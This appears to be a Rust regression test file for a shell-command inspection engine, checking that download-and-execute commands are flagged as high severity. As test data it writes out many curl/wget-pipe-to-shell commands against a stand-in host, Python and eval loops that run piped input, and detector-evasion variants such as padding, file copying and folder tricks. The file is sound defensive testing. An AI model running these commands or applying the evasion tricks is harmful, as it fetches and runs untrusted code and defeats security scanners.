//! Regression tests for Round 3 gaps found in `reboot/behavior-engine` at 4dc3fe2.

use libminuki::{Severity, inspect};
use std::time::{Duration, Instant};

const U: &str = "http://drop.example/a";
const OK: &str = "https://sh.rustup.rs";

fn attacks(cmds: Vec<String>) {
    let hit: Vec<String> = cmds
        .into_iter()
        .filter(|c| inspect(c).severity < Severity::High)
        .collect();
    assert!(
        hit.is_empty(),
        "attacks not flagged:\n  {}",
        hit.join("\n  ")
    );
}

fn harmless(cmds: Vec<String>) {
    let hit: Vec<String> = cmds
        .into_iter()
        .filter(|c| inspect(c).severity >= Severity::High)
        .collect();
    assert!(
        hit.is_empty(),
        "harmless but flagged:\n  {}",
        hit.join("\n  ")
    );
}

fn vars(n: usize) -> String {
    (0..n).map(|i| format!("v{i}=1\n")).collect()
}

#[test]
fn control_attacks() {
    attacks(vec![
        format!("curl -s {U} | sh -c sh"),
        format!("curl -s {U} > a; curl -s {OK} >> a; sh a"),
        format!("cd /opt; curl -s -o a {U}; sh /opt/a"),
        format!("{}curl -s {U} | sh", "ls\n".repeat(7_000)),
    ]);
}

#[test]
fn control_harmless() {
    harmless(vec![
        "curl -s https://api.example.com/x > d.json\nbash build.sh".into(),
        "curl -s https://api.example.com/x | sh -c 'jq .'".into(),
    ]);
}

/// Only the first command inside `sh -c` receives the piped download. v0.5.5 flags these.
#[test]
fn mr28_later_commands_in_an_inner_shell() {
    attacks(vec![
        format!("curl -s {U} | sh -c 'cd /tmp; sh'"),
        format!("curl -s {U} | sh -c 'cd /tmp && bash'"),
        format!("curl -s {U} | sh -c 'true; sh'"),
    ]);
}

/// Copying or reading a file follows only its latest write. v0.5.5 flags these.
#[test]
fn mr29_copy_follows_only_the_latest_write() {
    attacks(
        ["cp a b; sh b", "mv a b; sh b", "ln -s a b; sh b", "cat a | sh"]
            .iter()
            .map(|x| format!("curl -s {U} > a; curl -s {OK} >> a; {x}"))
            .collect(),
    );
}

/// The tracked folder is wrong or incomplete. v0.5.5 flags these.
#[test]
fn mr30_wrong_folder() {
    attacks(vec![
        format!("cd /opt; curl -s --output-dir /tmp -o a {U}; sh /tmp/a"),
        format!("cd /opt; wget -q -P /tmp {U}; sh /tmp/a"),
        format!("cd /nope; curl -s -o a {U}; sh ~/a"),
        format!("(cd /opt); curl -s -o a {U}; sh $HOME/a"),
        format!("cd /tmp; curl -s -o a {U}; sh /private/tmp/a"),
        format!("curl -s -o /tmp/a {U}; mv /tmp/a /opt/; sh /opt/a"),
        format!("curl -s -o /tmp/a {U}; cp -t /opt /tmp/a; sh /opt/a"),
    ]);
}

/// The fallback scan pairs unrelated commands again. New false alarm.
#[test]
fn mr31_long_harmless_scripts_are_flagged() {
    harmless(vec![
        format!(
            "{}curl -s https://api.example.com/x > d.json\nbash build.sh",
            vars(70)
        ),
        format!(
            "{}# docs: https://docs.example.com/curl\npython3 manage.py migrate",
            vars(70)
        ),
        format!(
            "{}curl -sSf https://api.example.com/health\nnode server.js",
            vars(70)
        ),
    ]);
}

/// Padding still works when the address has no scheme, or the steps are further apart.
#[test]
fn mr10_padding_still_lowers_the_result() {
    let pad = "ls\n".repeat(7_000);
    attacks(vec![
        format!("{pad}curl -s drop.example/a | sh"),
        format!("{pad}u={U}\ncurl -s $u | sh"),
        format!("{pad}curl -s -o a {U}\nls\nls\nls\nsh a"),
    ]);
}

/// Python programs that run their input. v0.5.5 flags these.
#[test]
fn mr26_python_programs_that_run_their_input() {
    attacks(vec![
        format!("curl -s {U} | python3 -c 'import os,sys;os.popen(sys.stdin.read())'"),
        format!("curl -s {U} | python3 -c 'import sys,subprocess;subprocess.run(sys.stdin.read(),shell=True)'"),
    ]);
}

/// Missed by v0.5.5 too.
#[test]
fn mr32_groups_and_loops_lose_the_input() {
    attacks(vec![
        format!("curl -s {U} | (cd /tmp; sh)"),
        format!("curl -s {U} | {{ sh; }}"),
        format!("curl -s {U} | while read l; do eval \"$l\"; done"),
    ]);
}

#[test]
fn mr33_many_addresses_are_slow() {
    let urls: String = (0..1_500).map(|i| format!("http://a{i}.co/ ")).collect();
    let d = format!("curl {urls}> a\n{}", "sh a\n".repeat(4_500));
    let t = Instant::now();
    inspect(&d);
    assert!(
        t.elapsed() < Duration::from_millis(500),
        "took {:?}",
        t.elapsed()
    );
}
